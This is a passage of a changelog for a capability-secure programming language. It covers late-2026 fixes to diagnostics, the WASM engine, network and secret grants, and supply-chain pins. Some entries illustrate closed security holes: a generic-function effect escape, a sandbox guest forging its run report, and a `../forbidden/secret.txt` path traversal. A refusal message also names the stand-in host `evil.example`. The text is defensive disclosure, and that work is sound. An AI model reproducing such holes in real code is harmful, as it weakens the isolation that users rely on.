- **Added: `broker.log` names each time the daemon did not run for 100 ms or more** while a dead-man is armed.

### a write refused through a written type says the type made it `val`, 2026-10-29

- **Improved: a write refused because a `let`'s written type made it `val` says so, at the type** (the agent test
  campaign's C6, RW 6.37). `let b: List[Int] = []` then `b.push(2)` was refused *"cannot write a list element (push)
  through a `val` receiver"*, though the program wrote no `val`: a written type with no capability keyword means `val`,
  where `let b = []` is `ref`. The same DL1604 now says that `b`'s written type names no reference capability, points at
  `List[Int]`, and says to write `let b: ref …` or to leave the type out. What is refused is unchanged.
- **Changed: the hint for a method on a value whose type is not known writes `ref`** (A12's DL0405). It suggested
  `let m: Map[Str, List[Str]] = Map()`, which makes the map read-only, so following it led to this DL1604. It now
  suggests `let m: ref Map[Str, List[Str]] = Map()`.
- **Docs:** `GETTING_STARTED.md` §3 states the rule and §10's table has the symptom; `delulu explain DL1604` says it.

### a `Map` lookup on the WASM engine copies nothing, 2026-10-29

- **Improved: `Map` lookups and updates on `--engine wasm` take a quarter of the time** (the agent test campaign's A5, RW
  6.36). A word count over 2 MB, 372,300 words into a `Map[Str, Int]`, took 1.28–1.32 s in its counting loop on WASM,
  against 0.63–0.80 s on the interpreter. It now takes 0.29 s. The engine finds a key by binary search over the map's
  pairs in the guest's memory. Each probe copied its pair's key out into a new string, and each call copied the map's
  header, about 14 allocations for a `get` and an `insert`. The keys are now compared where they lie, and the
  answers are unchanged.

### the WASM engine's call depth is documented, 2026-10-29

- **Docs: how deep a recursion runs on each engine** (the agent test campaign's A4, RW 6.35). The interpreter's
  bound, 10,000 frames, was documented; the WASM engine's was not. Its bound is the guest's stack, so it depends on each
  frame's size: a one-parameter recursion ran 16,351 calls deep and was refused by 16,448. `GETTING_STARTED.md` and
  `docs/for-agents.md` now say so, with the advice to write such a recursion as a loop.

### a name in another script, and a missing expression, are each refused once, 2026-10-29

- **Improved: a name written in another script is refused once, as a name** (the agent test campaign's C12, RW 6.34).
  `fn 计算(x: Int)` drew DL0101 *"unexpected character"* for each of its letters at each place it was written, then
  DL0201 *"expected a name"*. It now draws one DL0101 per word: *"`计算` is not a name: identifiers are ASCII letters,
  digits and `_`"*. Identifiers are still ASCII only. A program with such a name is refused as before.
- **Improved: where the parser could not read an expression, no second refusal follows at the same place** (C13).
  The placeholder the parser put there was typed `Int`. So `if { 1 } else { 2 }` and a 200-deep `if` were also refused
  *"`if` condition must be Bool"*, at the place DL0202 or DL0210 had already named. The placeholder now has an unknown
  type.
- **Docs: a mint is pure, and checked at its call** (C15). `GETTING_STARTED.md` said minting is pure, and a reader took that
  to mean a mint is never refused. It now says that a mint the run was not granted is refused where it is written
  (DL0703), on an ordinary run and under `--lease` alike.

### a refused network mint names the host it asked for, 2026-10-29

- **Improved: `root.http([...])` for a host granted nothing names that host** (the agent test campaign's B4, RW 6.33).
  The refusal read "`network host` was not granted to this program — pass `--grant net=HOST`": a placeholder where
  the request belongs. Under `--lease` it read "does not carry `net=HOST`", so it could not say which host was asked for. It
  now reads "network access to `evil.example` was not granted to this program — pass `--grant net=evil.example`".
  Under a lease it names `net=evil.example`, and `net.special=` for a special-use host. This is the same on both engines and under
  `authority --within`. The code (DL0703) is unchanged.

### `IoErr::Other` says the kind of failure, the same on every OS, 2026-10-29

- **Changed: `IoErr::Other(m)` carries the kind of failure, never the operating system's own message** (D-V2-193, the
  agent test campaign's B11, RW 6.32). Reading or writing a 300-character file name gave a program *"The filename,
  directory name, or volume label syntax is incorrect. (os error 123)"* on Windows, in the machine's language, and other
  words on Linux and macOS. `m` is now the kind of failure, such as `invalid filename` or `is a directory`, on every OS
  and both engines. The variants are unchanged, and so is when each is chosen.

### a refused path or URL is quoted as written; a scheme refusal says what the URL lacks, 2026-10-29

- **Fixed: a refused path or URL was quoted with every backslash doubled** (the agent test campaign's B6, RW 6.31).
  A path refused as `DL0904` (on both engines), and the operator's `note: the request to … was not delivered`, quoted
  it through Rust's debug escaping, so `\\?\C:\x` read `\\\\?\\C:\\x`. Both now quote it as written. Each
  control character, line break and character that reorders a line is still shown escaped (`\u{1b}`), as everywhere
  else a terminal is written.
- **Fixed: a URL refused for its scheme was told "there is no plain-HTTP path"** (B7) whatever it was: `HTTPS://`, `https:host`,
  `//host`, a bare host, `file:`, `ftp:` or the empty URL. The note now says the URL does not begin with `https://` (lower case,
  two slashes, then the host). The refusal itself, and what the program is told (`Refused`), are unchanged.

### five refusals name the mistake that was made, 2026-10-29

- **Improved: five refusals now name the mistake that was made** (the agent test campaign's A6, C7, C8, C10 and C16,
  RW 6.30). Each keeps its code.
  - `"a" < "b"` is one DL0401: *a `Str` has no order*. It was refused twice, as "arithmetic expects Int or Float", once
    per side. Any other comparison of the wrong type now says *comparison expects Int or Float*, so `1 < 2 < 3` reads that way too.
  - `load("x.dpx")` is DL0403 alone, naming `load(host, path, grant)`. The path was also judged as the host and called a
    forged capability (DL0601).
  - A function kept in a record field and called as a method (`h.run(1)`) is still DL0405, and now says how a field's function is
    called: `(h.run)(…)`.
  - A reserved word is refused for its own reason (DL0106). `tag` and the other five reference capabilities are
    refused as reference capabilities. `plugin`, `secret` and `cap` are refused so that no declared name can pose as an
    authority-bearing type. Only `async`, `await`, `trait`, `impl`, `where` and `pure` are still "reserved for a future
    stage", which every word used to be called. `delulu explain DL0106` lists the three groups.
  - `const N: Int = 3` is DL0208 saying a module constant is written with `let`. It was a bare "expected an item".

### the interpreter runs loops and calls faster, 2026-10-29

- **Improved: the interpreter takes 1.5× to 2.1× less time on loops, calls and `match`** (A14, RW 3.24). A merge sort of
  100,000 `Int`s took 8.2 s and now takes 5.0 s; Study C's `loop_sum_1m` took 694 ms and now takes 327 ms. Both were
  measured on the same Windows laptop, old binary against new, and the programs print the same output as before. The changes:
  - A variable is found by comparing names, not by hashing its name in every scope it passes through.
  - Assigning to a variable no longer allocates its name.
  - A block without `let`, and a `match` arm that binds nothing, no longer get a scope of their own.
  - A call to one of the module's functions evaluates its arguments straight into the callee's scope.
  - `Some`, `None`, `Ok` and `Err` share their names.
  - `==` of two `Int`s, `Float`s, `Bool`s or `Str`s no longer allocates.

  No program's behaviour changes. For heavy computation, `--engine wasm` is still about 100 times faster: the merge
  sort takes 56 ms there.

### `str()` of a `Float` from `r.float()` runs on WASM, 2026-10-27


- **Fixed: `str(r.float())` was refused on `--engine wasm`** with DL1201 *"str() of this type … compile so far"*. The
  WASM engine prints a `Float` through the interpreter's own formatting. It brought that in only when the program had
  a float literal, a `float(…)` or `parse_float(…)` call, or a `Float` in a function's signature, so a program whose
  floats all came from `r.float()` had none. It now asks the checker for any `Float` value. Both engines print
  alike, and the refusal's text no longer says a `Float` needs the foreign interface.

### a write refused after a call names that call, 2026-10-27


- **Improved: DL1604 names the call that made a variable `val`** (A1). Take `let xs = [1, 2]`, then `len_of(xs)`,
  where the parameter has no capability keyword and so is `val`, then `xs.push(4)`. The call is accepted, and `xs`
  becomes `val` from then on, because the callee may keep it. The write was refused at the write alone, with nothing
  pointing at the call. Now the error:
  - names the callee and its parameter, and labels the argument at the call, *"`xs` became `val` here"*;
  - says what to write instead: declare the parameter `box` if the function only reads (it then reads a `ref` without
    keeping it), or write before the call.

  The rule itself is unchanged. `GETTING_STARTED.md` §10 described the older behaviour (a DL1603 at the call) and is
  corrected, and `delulu explain DL1604` describes the case.

### `--seed` and `--clock fixed:` reach every actor, 2026-10-27


- **Fixed: an actor's `Cap[Rand]` and `Cap[Clock]` ignored `--seed` and `--clock fixed:`** (ACTOR-DETERMINISM-1,
  D-V2-192). Both settings were held per thread, and an actor runs on a worker thread that never saw them. So under
  `--seed 7`, `main` drew the same numbers on every run but an actor did not, even with `--actors-threads 1`. Under
  `--clock fixed:1000`, an actor read the wall clock.
  - Now every actor reads the fixed clock.
  - Each actor draws from a stream of its own, keyed by who spawned it and when. Its draws are the same on one worker
    or many, and spawning draws nothing from the program's own sequence.
- **Documented:** what `--seed` does not fix is the order in which different actors' turns interleave. Messages are
  ordered per sender only (Stage 7), so the lines several actors print may come in another order on another run (A11).

### every `--seed` draws its own sequence; seeded sequences change, 2026-10-27


- **Changed: a seed is mixed (splitmix64) before it starts the random generator, so every seed draws a sequence of its
  own** (D-V2-191). Before, the generator started at `seed | 1`, which caused two problems:
  - `--seed 2` and `--seed 3` drew the same numbers, as did every even seed and the odd one after it. A sweep over seeds
    ran each case about twice.
  - A small seed drew tiny numbers first. Seed 1's first `r.float()` was `5.9e-11`.

  This covers `run --seed`, `delulu test`, sandboxed runs and the unseeded default, on the interpreter and the WASM
  engine alike.
- **Breaking for recorded seeds:** a run recorded under `--seed N` with 1.x draws different numbers under 2.0.0. The
  same seed still draws the same sequence every run, on both engines.

### an empty `rand.int` range is DL0908, not a scope violation, 2026-10-27


- **Changed: `r.int(lo, hi)` with `hi <= lo` faults with the new code `DL0908`, *an argument outside what the operation
  accepts*, instead of `DL0904`, *capability scope violation*** (A15, D-V2-190). The range names no value to draw, which
  is the program's own bug, not an authority event. Both engines say why in the same words:
  *"rand.int(lo, hi) draws from lo up to but not including hi, so it needs lo < hi; it was given lo = 5, hi = 5"*.
  A harness that matched `DL0904` for this fault now sees `DL0908`. `DL0904` still means what it always meant: a path or
  host outside a grant.
- **Documented:** `r.int(lo, hi)` draws from `lo` up to but not including `hi`, so `r.int(1, 7)` rolls a die. See
  `delulu explain DL0908`, `docs/for-agents.md` (*Determinism*) and the book.

### `zstd` leaves the build: wasmtime is built without its compilation cache, 2026-10-27


- **Security: RUSTSEC-2026-0391, -0398, -0403 and -0410, published by 2026-10-27, no longer apply: the crates they name
  are gone from the build.** All four are against `zstd` 0.13.3, `zstd-safe` 7.2.4 and `zstd-sys` 2.0.16. Only
  wasmtime's compilation cache brought them in: an optional feature that keeps compiled native code in a directory on
  disk and loads it back. wasmtime 48.0.7 is the newest release of the 48 long-term-support line, and it still needs
  `zstd` 0.13. DeluluLang never turned the cache on, so this code was compiled in but never ran: wasmtime's `Config::new()`
  leaves it off, and nothing here calls `Config::cache`. `delulu-wasm` now builds wasmtime with its default features
  except `cache`, and every other feature resolves as before. 21 packages leave the lockfile, the three `zstd` crates
  among them; none is added, and no remaining crate changes version.

### `r.float()` and `http.get_with` run on WASM, 2026-10-26


- **Added (A21):** `Cap[Rand].float()` compiles to WASM (`--engine wasm`, `build --target wasm`, a contained plugin granted
  `Rand`). Until now it was DL1201 there. Under `--seed`, a run draws the same floats and ints in the same order on both
  engines.
- **Added (A21):** `Cap[Http].get_with(url, headers)` compiles to WASM. The host sends it as the interpreter does, under
  the same custody, and with the same trace (the URL, never a header's value).

### A10: an empty list filled later with a sum or a record runs on WASM; a WASM refusal names its line, 2026-10-26


- **Fixed (A10):** `let out = []`, then `out.push(TNum(1))` with a sum or a record, ran on the interpreter and was refused
  on `--engine wasm` and `build --target wasm` (DL1201), though the checker knew the list's type. It runs on both now.
- **Fixed (A10):** a program the WASM backend refuses (DL1201, DL1205) is refused at the expression it cannot compile —
  `file:line:col` and the source line in the human form, `spans` in `--json` — on `run --engine wasm`,
  `build --target wasm` and a contained plugin's build. Before, the refusal named no line. The message is unchanged.
- **Fixed (A16):** an actor field or parameter of a type the WASM backend cannot hold is refused at that type, and the
  refusal reads as a sentence ("an actor field `Collector.out` of a type outside the Int/actor-reference subset").

### every route that runs a package holds its dependencies to their pins; a sandboxed run's report is the runtime's; DL1001's repair parses, 2026-10-25

- **Fixed (supply chain, D-V2-186, RW 4.85): `delulu run DIR` ran a dependency its authority pin refuses** (RUN-PIN-1).
  A dependency pinned `effects = []` that writes, or one with no pin, was DL1001 under `check`, `build` and `lock` and
  ran under `run` — the interpreter, `--sandbox` and `--engine wasm` — and under `build --target wasm` (its `.dwx` too),
  `test`, `deploy plan`, `publish`, `add` and `sandbox policy`. Every one of them now refuses it with DL1001 (or DL1009
  for a package beyond its own manifest) before any code runs. `authority`, `why` and the Atlas still report on it.
  **Breaking** only for a package whose dependencies break their pins: `build` already refused it.
- **Fixed (D-V2-21, RW 4.84): `run --sandbox` accepted a `--report-out` inside a scope the program may write**, and
  the guest could write a counterfeit report where the runtime's would go. It is refused before anything runs, as the
  ordinary run refuses it — for `--grant` scopes, a dry run (`--mode audit`) included, and for a lease's once redeemed.
- **Fixed (RW 6.16): DL1001's repair `insert_dependency_pin` wrote TOML that does not parse** for a dependency written
  `lib = { path = "../lib" }` (the form `delulu add` writes): it appended `[dependencies.lib.authority]`, which TOML
  refuses after an inline table. The pin now goes inside the inline table; its label reads "add an `authority` pin to
  this dependency".
- **Changed (RW 6.19, 6.20): two refusals say what is missing.** A method on a value whose type is not known yet named an
  inference variable (`type 't9 has no method concat`); DL0405 now says the type is not known at that call and where to
  write it. DL1703 for a test in a file no package encloses spoke of a `delulu.toml` there is none of; it now names
  `--test-authority`.
- **Fixed (RW 2.22): `return` ends a function, and a match arm or a branch, on both engines.** A function whose last
  statement was `return x` was refused DL0401 ("expected `Int`, found `Unit`"); `None => return Err(…)` in a match arm was
  DL0202 and ten diagnostics of cascade. A block that ends in `return` now takes whatever type its place expects (its value
  is still held to the function's return type), and `return` may stand where an expression is expected — `delulu fmt`
  writes it as a block. On `--engine wasm` a branch that returns no longer decides its `match`'s or `if`'s type (it was
  refused DL1201).
- **Fixed (RW 6.18): `grants propose` files the reach a special-use egress refusal asks for.** A request the egress
  client refused because its host is a special-use address leaves no refused call — the program gets `Err` — and
  `propose` answered "the report records no refusal". It now proposes `net.special=` for the run's node's own entry for
  that host (or the host alone), filed and approved like any other proposal.
- **Added (D-V2-188, RW 4.86): a lease can carry a special-use reach.** `grants delegate --net-special HOST` (and
  `grants certify --net-special HOST`) gives a node the reach `--grant net.special=HOST` gives a run, so a run under the
  lease may connect to that loopback, private-range or metadata host; before, a leased run reached none. A child holds the
  reach only where its parent does (DL0802), `grants diff` names it, and a node without one is byte-identical to before.
  `grants delegate --net` with a special-use host still makes the node, and says it has no special-use reach and which
  spelling gives one (D-V2-187).
- **Changed (RW 6.17): a network entry wider than its grant is named as that.** `root.http(["127.0.0.1:GET,POST,PUT"])`
  under a grant of `127.0.0.1:GET,POST` was refused "`network host` was not granted — pass `--grant net=HOST`"; the
  refusal now names the entry, the host and its grants, and the entry as the grant to pass. A special-use host's remedy is
  `net.special=` (a plain `net=` never grants one). The code is DL0703 as before; `--within` and `deploy plan` say the
  same.

### `authority --within` decides a file use at its call, 2026-10-25

- **Fixed (D-V2-185):** a file use whose path the source writes is decided at its call. A program reading
  `../forbidden/secret.txt` through a capability for `./allowed` was *within* a boundary that `run` refused with DL0904;
  it is now *exceeds* there, at that call.

### `% 0` faults alike on both engines; three stale doc passages, 2026-10-24

- **Fixed: `x % 0` under `--engine wasm` reported DL0901 (integer overflow)**; it is DL0902 (division by zero), as
  on the interpreter (RW 4.83). `INT_MIN % -1` stays DL0901 on both.
- **Docs:** `for-agents.md` said `--lease` and `--broker` are refused under `--sandbox`; they apply there (RW 4.20),
  and each use the guest asks of the host is judged by the lease's node. `GETTING_STARTED.md` and `for-agents.md`
  said a secret-carrying request is "not yet" under `--engine wasm`; it runs there (D-V2-174, and `post_with_secret`
  since 2026-10-23).

### a top-level constant's value is checked, 2026-10-24

- **Fixed: `let NAME[: T] = value` at module level was never checked** (CONST-UNCHECKED-1, RW 4.82). Its value is
  now type-checked against its declared type, its names resolved, and it must be pure: a constant is evaluated
  before `main`, holding no authority, so `let W = spawn Worker()` is refused DL0501 (it performed `Async` that
  `authority` never named). An unannotated constant has one type at every use. **Breaking** only for a program
  whose constant was ill-typed, unresolvable or effectful — each failed at run time or did something unreported.

### a generic's own parameters are rigid in its body, 2026-10-24

- **Fixed (soundness): the effect row escaped through a generic function** (GENERIC-RIGID-1, D-V2-184, RW 4.81).
  Inside its own body a generic's type and row parameters could be decided by the body: `fn forge[T](x: Int) -> T
  { x }` checked, and `coerce[A, B](x: A) -> B { x }` or `hide[e](f: fn() -> Unit ! e) -> fn() -> Unit { f }` made
  an effectful closure pure, so a function `authority` listed as pure printed at run time. A generic's parameters
  are now rigid in its body (and an actor's in its members): the body must hold for every type and row a caller
  picks. **Breaking** only for a program that relied on the hole: its body is refused DL0401, naming the parameter
  (`expected T, found Int`).

### a certificate carries every dimension a delegation can, 2026-10-24

- **Fixed: under strict anchored roots, a lease can hold a broker-held secret** (CERT-SECRET-1, RW 4.80). `grants
  certify` now takes `--secret`, `--secret-to`, `--declassify`, `--foreign-c`, `--foreign-python` and `--budget`, as
  `grants delegate` does. A root enters a strict broker only through a certificate, so before this no delegation
  under it could name a secret (DL0802). A certificate names a secret and never carries its value (`--secret
  NAME=VALUE` is refused); the broker that adopts it holds the bytes (`delulu secrets set`).
- **Fixed: `toolchain --json` describes `net` and `net.special` with their methods** (`HOST[:METHODS][/PATH]`, D-V2-182).

### `http.post` and `http.post_with_secret` on the WASM engine, 2026-10-23

- **Added: `Cap[Http].post` compiles to WebAssembly** (`--engine wasm`, `build --target wasm`). The host performs it by
  the interpreter's own `post`, and its gate asks the custody by its method, as the interpreter's does: under
  `--broker daemon` the chain records the POST's `use` with its `method`. `post_with_secret` compiles too: the guest
  names the secret's handle and the host sends its bytes, as `get_with_secret`'s are sent.

### `http.post` and `http.post_with_secret`, 2026-10-23

- **Added: `Cap[Http].post(url, headers, body)`, the first request that is not a GET** (P9-05 (d), D-V2-183, RW 2.12).
  A program mints `root.http(["api.example.com:POST/v1/**"])`, and the operator grants the same line
  (`--grant net=api.example.com:POST/v1/**`). Under a grant naming no methods (GET alone) the POST is refused at its
  call (DL0904, in words about its method), and nothing connects. Its headers follow `get_with`'s rules; its body is at
  most 1 MiB. After a POST, a 301, 302 or 303 is followed as a GET with no body and judged as one. A 307 or 308 keeps
  the POST and its body, to the URL's own origin only; a redirect elsewhere is refused. The same checks run at L0,
  from a `--sandbox` guest (the host performs it), and under `--broker daemon` and `--lease`. There the chain's `use`
  record names the `method`, OCSF exports it as `http_request.http_method`, and a run report's hop names it.
  `authority --within` decides a POST by its method, and so does `deploy plan`, which uses the same verdict. Not yet on
  `--engine wasm`.
- **Added: `Cap[Http].post_with_secret(url, headers, header, secret, body)`**, an authenticated POST. The secret
  rides in one header as `get_with_secret`'s does: never declassified, sent only to its grant's audience
  (`--grant secret:NAME@HOST[:PORT]=…`, which `--grants` proposes). Under `--broker daemon` the broker hands over its
  bytes for that one origin, and the chain records the POST's `use` and the `send`. A capability minted without POST
  refuses it at the call before the broker is asked for a byte.
- **Changed: the primitive table's version is 8** (was 7). A `.dpx` whose DIR was checked against version 7 is refused
  with DL1503 and is rebuilt, as at every earlier bump.

### a `net` grant names its methods, 2026-10-23

- **Added: a `net` entry may name the HTTP methods it allows** (P9-05 (d), D-V2-182, RW 2.12):
  `--grant net=api.example.com:GET,POST/v1/**`. Methods are named after the host from `GET`, `HEAD`, `POST`, `PUT`,
  `PATCH` and `DELETE`, each once and in that order. An entry that names none allows **GET alone**, as every entry
  has until now, so no grant reaches more than it did. A program asks for the same scope in `root.http([...])`, never
  for a method its grant does not name. Every request is still a GET; under an entry that names POST alone it is
  refused at its call (DL0904, in words about the method), by the egress client on every hop and by the broker.
  `--within` and `deploy plan` decide the same way. The method set is ordered like the path patterns and proved in
  Z3. This is the dimension a primitive other than GET needs before it can exist.
- **Changed (stricter): a `net` entry naming a port is refused in words** (`net=api.example.com:8443`: "a `net`
  entry names no port"). Such an entry was accepted before and never matched a request.
- **Changed: `delulu sandbox policy FILE --format openshell` refuses a method-scoped `net` grant**, as it refuses a
  path-scoped one: the host alone would grant every method.

### a URL named by a `let` or a constant is read as its literal, 2026-10-23

- **Changed: `authority --grants`, `--within` and `deploy plan` read a request's or a send's URL through a name.** A URL
  bound once by a `let` (`let u = "https://example.com/admin"`) or by a module constant (`let API: Str = "https://…"`
  among the module's items) is now decided by its literal, as one written at the call always was. Before, it was taken
  as computed. Under a path-scoped boundary such a request was *inconclusive*; it is now *within* or *exceeds*, the second
  named at the request. A sent secret's audience was proposed as `HOST`; now it is the literal's `host:port`. A name
  that may hold another value at the call still counts as computed: one assigned in a branch, a loop or a closure, or a
  parameter or local `let` that shadows the constant.

### ctutils 0.4.5, 2026-10-23

- **Security: RUSTSEC-2026-0385, published on 2026-10-23, is fixed by a patch update.** `ctutils` 0.4.2 → 0.4.5. Before
  0.4.4, its constant-time mask functions could compile to a branch on common platforms, and its `u128` comparisons
  branched on 32-bit targets. Such a branch can leak a secret through timing. `ctutils` provides the constant-time
  comparisons and selects that ML-DSA uses when signing (`ml-dsa` 0.1.1). Only `delulu sign --hybrid` signs with
  ML-DSA, and it needs `--unstable` as well; verifying handles public data only. `ml-kem` also links `ctutils`. Nothing
  else in the lockfile moved.

### a reassigned secret is not attributed to its first value, 2026-10-23

- **Fixed: `authority --grants`/`--within`/`deploy plan` attributed a send of a secret reassigned in a branch, a loop or
  a closure to the secret first bound** (SEND-REBIND-1, RW 4.78), and could answer *within* for a boundary under which the
  run refuses the send. Such a send is now judged as a secret the source does not name.

### a sent secret is asked for and decided with its audience, 2026-10-23

- **Fixed: `delulu authority --grants` asked for a sent secret without the audience its sends need** (RW 2.11,
  D-V2-180). It printed `--grant secret:API_TOKEN=VALUE`, under which the program holds the secret and every send of it
  is refused. It now prints `--grant secret:API_TOKEN@api.example.com:8443=VALUE` (`HOST` for a computed URL).
- **Changed (stricter): `authority --within` and `deploy plan` decide each secret send against the boundary's audience.**
  A boundary granting the secret with no audience, or one naming another origin, now *exceeds*; both answered *within*,
  though the run refuses the send. A `deploy plan` profile's `secrets` may name an audience:
  `secrets = ["API_TOKEN@api.example.com:8443"]`.
- **Changed (stricter): `authority --within` and `deploy plan` decide each request by its path** (D-V2-181). A request
  outside the boundary's `net` path scope (`net=example.com/api/**`, a request to `/admin`) now *exceeds*, named at the
  request; it answered *within*, judging only the capability's mint.

### the checker follows a shared type once, and refuses one too large to write out, 2026-10-23

- **Changed (breaking for a program whose inferred type is over 100,000 parts): `delulu check` refuses a type too large
  to write out with DL0211** (RW 2.3, D-V2-179). A value built from itself at every step (`let a2 = Pair { l: a1,
  r: a1 }`) doubles its type each line: 22 such lines took 5.8 s to check, and each line doubled it. Such a program is
  now refused at the line where its type passes 100,000 parts (or the module's large types pass 2,000,000 in all), in
  about a tenth of a second. Ordinary programs take about 3% longer to check.
- **Fixed: the occurs check, unification and `==`'s equality check walked a type shared through its variables as its
  full tree.** `a22 == b22` of two such chains took 261 s; now 0.1 s.
- **Fixed: a record whose field is a user generic of an opaque type was admitted to `==` and `str`** (OPAQUE-FIELD-2,
  RW 2.21). `type W { b: Box[Secret[Str]] }` checked clean under `a == b`; it is now DL0605, as `Box[Secret[Str]]` is
  outside a record. No secret was exposed: the runtime answered `false` and printed `«secret»`.

### a record's width no longer costs per field, 2026-10-23

- **Fixed: building a record literal whose fields are written out of declared order was quadratic in the record's
  width** (RW 2.10, D-V2-178). The interpreter put the fields in order with a sort that scanned the declaration at every
  comparison: one literal of 6,400 fields took 1.1 s. It now looks up each field's place once; 250 literals of 1,600
  fields went from 9.79 s to 0.078 s.
- **Changed: reading or writing a field of a record wider than 16 fields costs the same whatever the field** (finding
  C55, published as a limit since 2026-07). A program reading the last of 1,600 fields 200,000 times took 4.1x as long
  as one reading a 4-field record's; now 1.1x. Records of 16 fields or fewer are scanned as before.

### a capability or a secret in a list, an option, a record or a map compiles to WASM, 2026-10-23

- **Added: on `--target wasm`, a capability or a secret may sit in a list, an option, a record field or a map's value**
  (RW 3.4, D-V2-177). The slot holds the host's handle, as a variable does; what the program does through it is the
  interpreter's, byte for byte. Before, each was refused with DL1201 and the program ran on the interpreter. Exposing a
  secret stays DL1205.

### `deploy plan` checks every request against the environment profile, 2026-10-22

- **Changed (breaking for a profile that names effects only): `delulu deploy plan` checks each service's requests, not
  only its effects** (RW 6.6, D-V2-176). Every path a service reads or writes, every host it calls, every secret and
  foreign library it holds is decided against the profile's `fs.read`, `fs.write`, `net`, `secrets`, `foreign.c` and
  `foreign.python`, the way `delulu authority --within` decides it. A request outside the profile, or one whose scope the
  source computes, refuses the whole plan (DL1909), named at the call that makes it. A profile that granted the `Net`
  effect without naming hosts now approves no service that makes a request: name the hosts. The approval says what it
  compared, and what a profile cannot grant (`net.special`, plugin roots, devices).
- **Fixed: `deploy plan`, `publish` and `add` check a package with dependencies whole.** They used a loader that cannot see
  a dependency, and refused every such package as one that "does not check cleanly", while `delulu authority` checked it.

### Delulu Core's type safety, machine-checked for a fragment, 2026-10-22

- **New: Progress, Preservation, Effect Soundness and No-forgery are machine-checked for the monomorphic, closed-row
  fragment of Delulu Core** (RW 5.1, D-V2-175). `docs/design/models/lean/DeluluCoreSafety.lean` (Lean 4.32.2, core only) covers
  functions carrying their effect rows, products, sums, the capability store, primitive operations with their refusal
  (the fault), attenuation, a primitive that invokes its callback, and secrets. It proves that a well-typed program
  never gets stuck, that every effect it performs on any run, cut anywhere, is one its type declares, and that every
  capability it can reach descends from one it was granted, with a scope no wider. Not yet covered: type variables and
  open rows. CI checks the proofs on every push, fails on any `sorry`, and requires three weakened rule sets to fail to
  check.
- **Changed: `DELULU_CORE.md` v0.4 states `verify` as implemented.** The calculus had given `Secret.verify` no effect,
  while the checker has typed it as `Declassify` since campaign finding P17-IF1. Stating it shows that `verify`'s
  `Declassify` is the one effect that no capability witnesses (`REMAINING_WORK.md` 2.6, unchanged). The language itself
  does not change.

### a WASM program holds a secret and sends it, 2026-10-22

- **New: `root.secret(name)`, `Cap[Http].get_with_secret` and `Secret.verify` run on `--engine wasm` and in a `.dwx`**
  (RW 3.4, D-V2-174). The program holds the secret as a handle, an index into the host's table, and the host keeps the
  secret: its value under embedded custody, the broker's handle under `--broker daemon`. A request sends it from the
  host with the interpreter's own code: the audience check, the egress client, the custody check on the URL's host and,
  under the daemon, the broker's `send` record. `verify` compares two secrets there. The traces are the interpreter's.
  No byte of a secret is in the program's memory or in the artifact. Until now a program that so much as minted a
  secret was refused (DL1205), so `examples/demo.delulu` could not build. It now runs on WASM and prints what the
  interpreter prints, and 15 of the 17 programs in the corpus and examples build.
- **Unchanged: what would put a secret's bytes in the program is still DL1205.** That is `Secret.expose`,
  `root.declassify()` (whose one use is `expose`; it was refused as an unsupported method, DL1201) and `Secret.map`,
  which runs the program's own function on the bytes. A program that uses them runs on the interpreter. An artifact
  whose manifest does not declare `Declassify` is refused at its first `verify` (DL1202).

### a package builds to one `.dwx`, 2026-10-22

- **Added: `delulu build <package-dir> --target wasm` builds a whole package into one `.dwx`** (RW 3.4). It compiles
  exactly the program `delulu run <package-dir>` would run: dependencies resolved, everything checked as a workspace,
  then flattened into one module. The authority it embeds carries the package manifest's scopes. By default the artifact
  is written to `target/<name>/<name>.dwx`, next to the package's `interface.json`; `--out` puts it elsewhere. Until
  now a package directory was refused with a note to try `delulu build .`, which is what had been typed, so a program
  of more than one module had no artifact. The four-package `station` corpus program now builds to one `.dwx` whose
  output, and the files it writes, match `run .`.

### `broker stop` waits for the daemon to exit, 2026-10-22

- **Changed: `delulu broker stop` returns only after the daemon has exited, and says `ok: broker stopped`** (RW 7.19).
  Before, it returned as soon as the daemon acknowledged the request, while the daemon was still shutting down. On
  Windows a running daemon holds its state directory, so deleting the directory straight after `stop` failed with
  "being used by another process", and `stop` followed by `start` could find the old daemon still there. `stop` waits
  up to 5 s. If the daemon hasn't exited by then, it says so and names the pid.

### a grant naming a network share is warned of on Windows, 2026-10-22

- **Added: on Windows, an `fs.read`, `fs.write` or `plugin` grant that names a network share (`\\server\share`, either
  slash) prints a warning** (RW 4.17). The warning names the server, because reaching the share can send this Windows
  user's NTLM credentials to it. The grant still works: it's the operator's choice, while a program's own paths can't
  name a share. The warning appears once per command. On other systems `//server/share` isn't a network path, so
  nothing is printed.

### the broker log names a late answer, 2026-10-22

- **Added: `broker.log` names every answer the daemon gave more than 500 ms after the request arrived** (RW 7.17). The
  line gives the request's kind, how long it waited for the requests ahead of it, and how long it took itself, for
  example: *"a Status request was answered 2499 ms after it arrived: 2495 ms waiting for the requests ahead of it, 4 ms
  handling and answering it"*. A device's authority probe waits 1 s, and a run reports a probe that got no answer in
  time as `operator-revoke`, the same as a revoke. Now the log shows which it was.

### the cycle collector keeps what a map holds, 2026-10-22

- **Fixed: a list held in an actor's map could be emptied by the cycle collector** (GC-MAP-1, RW 4.77). The collector
  didn't look inside maps. So a list or record that an actor could reach only through a map looked like garbage, and a
  sweep emptied it in place. A map holding `[1, 2, 3]` read back as `[]`, and the only sign was a "collected" count
  under `--trace-memory`. This affected actor programs since maps were added (2026-09-20).
- **Fixed: a garbage cycle through a map in an actor was never collected.** The collector didn't track maps, so
  cycles through them leaked. Maps are now tracked and collected the same way lists are.

### `--debug-rcaps` on a deep graph, 2026-10-22

- **Fixed: `--debug-rcaps` ran out of memory on a deeply nested graph moved to an actor** (RW 4.75). A 100,000-deep
  `iso` graph moves without the flag, but under it the run stopped at the 1 GiB budget. The flag's uniqueness check now
  walks the graph without recursion, builds paths only for what it reports, and names the same path as before.

### lists, maps and options nest on the WASM engine, 2026-10-22

- **New: lists, maps, options and results nest on the WebAssembly engine** (RW 3.4, D-V2-173). A list of lists, a list
  of options, a map of lists, an option of an option, and a map in a record field now compile with `--target wasm` and
  `--engine wasm`. Before, each was refused with DL1201. They are shared as on the interpreter, so a list pushed to is
  seen through every list holding it. A list or a record field holding a function or a capability still runs only on
  the interpreter.

### deep values print and compare, 2026-10-22

- **Fixed: `str` or `==` of a deeply nested value crashed the process** (DATA-DEPTH-1, RW 4.74). A linked list of records
  built in a loop crashed the interpreter at 300,000 links with a stack overflow, inside the default memory budget. On
  the WASM engine it crashed at 100,000, and that includes `.dwx` files and Contained plugins. Both engines now print and
  compare such a value whole, with the same text as before.
- **Fixed: a hand-written WebAssembly module could crash its host with a deeply nested type descriptor.** One deeper
